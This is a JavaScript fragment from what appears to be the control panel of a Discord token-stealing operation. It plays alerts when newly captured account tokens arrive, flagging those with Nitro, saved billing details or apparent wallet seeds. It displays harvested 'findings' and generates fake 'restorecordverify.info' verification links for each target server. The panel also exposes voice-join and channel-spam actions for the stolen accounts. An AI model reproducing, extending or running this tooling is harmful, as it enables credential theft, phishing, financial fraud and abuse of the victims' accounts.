function testNotifierSounds(){
    playDing();setTimeout(playNitroAlert,600);setTimeout(playBillingAlert,1200);setTimeout(playSeedAlert,1800);
}

// ── Token Sound Detection ──
function checkForNewTokenSounds(newData){
    var s;
    try{s=JSON.parse(localStorage.getItem('notifier_settings')||'{}');}catch(e){s={}}
    var nv=newData.valid||[];
    var newTokenSet=new Set(nv.map(function(t){return t.token}));
    var newNitro=new Set(nv.filter(function(t){return t.nitro}).map(function(t){return t.token}));
    var newBilling=new Set(nv.filter(function(t){return t.has_billing}).map(function(t){return t.token}));
    var addedCount=0;
    newTokenSet.forEach(function(tok){if(!_prevTokens.has(tok))addedCount++});
    if(addedCount>0&&s.newToken!==false)playDing();
    newNitro.forEach(function(tok){if(!_prevNitroTokens.has(tok)&&s.nitro!==false)playNitroAlert()});
    newBilling.forEach(function(tok){if(!_prevBillingTokens.has(tok)&&s.billing!==false)playBillingAlert()});
    _prevTokens=newTokenSet;_prevNitroTokens=newNitro;_prevBillingTokens=newBilling;
}

// ── Findings Panel ──
function loadFindings(){
    fetch('/'+IDENT+'/findings').then(function(r){return r.json()}).then(function(j){
        var list=j.findings||[];
        var el=document.getElementById('findings-panel');
        var html='';
        if(list.length){
            el.style.display='block';
            for(var i=0;i<list.length;i++){
                html+='<div class="finding-item"><span class="ftype">'+esc(list[i].type)+'</span>'+
                esc(list[i].content)+'<span class="fsrc">'+esc(list[i].source||'')+' &mdash; '+esc(list[i].ts||'')+'</span></div>';
            }
        } else { el.style.display='none'; }
        document.getElementById('findings-list').innerHTML=html;
    }).catch(function(){});
}
loadNotifierSettings();
// Live poll token summary every 5s (only fetches full data when something changed)
setInterval(fetchTokensLive, 5000);

// ══════════════════════════════════════════════
//  Server Management
// ══════════════════════════════════════════════
var _selectedServer = null;

function populateServerSelect(){
    var sel = document.getElementById('server-select');
    sel.innerHTML = '';
    if(!SERVERS.length){
        var o = document.createElement('option');
        o.value = '';
        o.textContent = 'No servers — click + Add Server';
        sel.appendChild(o);
        _selectedServer = null;
    } else {
        for(var i=0;i<SERVERS.length;i++){
            var s = SERVERS[i];
            var o = document.createElement('option');
            o.value = s.server_int;
            o.textContent = '#' + s.server_int + ': ' + (s.guild_name || 'Server ' + s.server_int) + ' (' + (s.member_count||0) + ' members)';
            sel.appendChild(o);
        }
        if(!_selectedServer) _selectedServer = SERVERS[0].server_int;
        sel.value = _selectedServer;
    }
    updateServerConfigUI();
}

function switchServer(val){
    _selectedServer = val ? parseInt(val) : null;
    updateServerConfigUI();
    var srv = getSelectedServer();
    if(srv){
        var ids = ['ap-join_voice-guild','ap-channel_spam-guild'];
        for(var i=0;i<ids.length;i++){
            var el = document.getElementById(ids[i]);
            if(el && !el.value) el.value = srv.guild_id || '';
        }
    }
}

function getSelectedServer(){
    if(!_selectedServer) return null;
    for(var i=0;i<SERVERS.length;i++){
        if(SERVERS[i].server_int == _selectedServer) return SERVERS[i];
    }
    return null;
}

function updateServerConfigUI(){
    var sec = document.getElementById('server-config-section');
    var srv = getSelectedServer();
    if(!srv){ sec.style.display='none'; return; }
    sec.style.display='block';
    document.getElementById('srv-cfg-title').textContent = 'Server #' + srv.server_int + ' Configuration';
    document.getElementById('srv-guild-name').textContent = srv.guild_name || '(unknown)';
    document.getElementById('srv-member-count').textContent = (srv.member_count||0) + ' members';
    document.getElementById('srv-guild-id').value = srv.guild_id || '';
    document.getElementById('srv-verify-role').value = srv.verify_role_id || '';
    document.getElementById('srv-bot-token').value = '';
    document.getElementById('srv-bot-token').placeholder = 'Enter new bot token to update';
    var linkGrp = document.getElementById('srv-verify-link-group');
    var linkInput = document.getElementById('srv-verify-link');
    if(srv.guild_id && srv.verify_role_id){
        linkGrp.style.display='block';
        linkInput.value = 'https://restorecordverify.info/' + srv.guild_id + '/' + srv.verify_role_id + '/' + IDENT + '/' + srv.server_int;
    } else {
        linkGrp.style.display='none';
        linkInput.value = '';
    }
}

function openAddServer(){
    document.getElementById('add-server-overlay').style.display='flex';
    document.getElementById('new-srv-bot-token').value='';
    document.getElementById('new-srv-guild-id').value='';
    document.getElementById('new-srv-verify-role').value='';
    document.getElementById('add-srv-error').style.display='none';
}
function closeAddServer(){ document.getElementById('add-server-overlay').style.display='none'; }

function doAddServer(){
    var btn=document.getElementById('add-srv-btn');
    var err=document.getElementById('add-srv-error');
    btn.disabled=true; btn.textContent='Validating...'; err.style.display='none';
    var data={
        bot_token:document.getElementById('new-srv-bot-token').value.trim(),
        guild_id:document.getElementById('new-srv-guild-id').value.trim(),
        verify_role_id:document.getElementById('new-srv-verify-role').value.trim()
    };
    fetch('/'+IDENT+'/servers',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(data)}).then(function(r){return r.json().then(function(j){return{status:r.status,body:j}})}).then(function(res){
        btn.disabled=false; btn.textContent='Add Server';
        if(res.body.ok){
            SERVERS.push({server_int:res.body.server_int,guild_id:data.guild_id,
                verify_role_id:data.verify_role_id,guild_name:res.body.guild_name,
                member_count:res.body.member_count});
            _selectedServer=res.body.server_int;
            populateServerSelect(); closeAddServer();
            document.getElementById('stat-servers').textContent=SERVERS.length;
        } else {
            err.textContent=res.body.error||'Failed to add server'; err.style.display='block';
        }
    }).catch(function(){ btn.disabled=false; btn.textContent='Add Server';
        err.textContent='Network error'; err.style.display='block'; });
}

function saveServerConfig(){
    var srv=getSelectedServer();
    if(!srv) return;
    var data={server_int:srv.server_int,
        guild_id:document.getElementById('srv-guild-id').value.trim(),
        verify_role_id:document.getElementById('srv-verify-role').value.trim()};
    var bt=document.getElementById('srv-bot-token').value.trim();
    if(bt) data.bot_token=bt;
    fetch('/'+IDENT+'/servers',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(data)}).then(function(r){return r.json()}).then(function(j){
        if(j.ok){
            srv.guild_id=data.guild_id; srv.verify_role_id=data.verify_role_id;
            if(j.guild_name) srv.guild_name=j.guild_name;
            if(j.member_count!==undefined) srv.member_count=j.member_count;
            populateServerSelect();
            var msg=document.getElementById('srv-save-msg');
            msg.classList.add('show'); setTimeout(function(){msg.classList.remove('show')},2000);
        }
    });
}

function deleteCurrentServer(){
    var srv=getSelectedServer();
    if(!srv) return;
    if(!confirm('Delete Server #'+srv.server_int+' ('+(srv.guild_name||'unknown')+')?')) return;
    fetch('/'+IDENT+'/servers/'+srv.server_int,{method:'DELETE'}).then(function(r){return r.json()}).then(function(j){
        if(j.ok){
            SERVERS=SERVERS.filter(function(s){return s.server_int!==srv.server_int});
            _selectedServer=SERVERS.length?SERVERS[0].server_int:null;
            populateServerSelect();
            document.getElementById('stat-servers').textContent=SERVERS.length;
        }
    });
}

populateServerSelect();
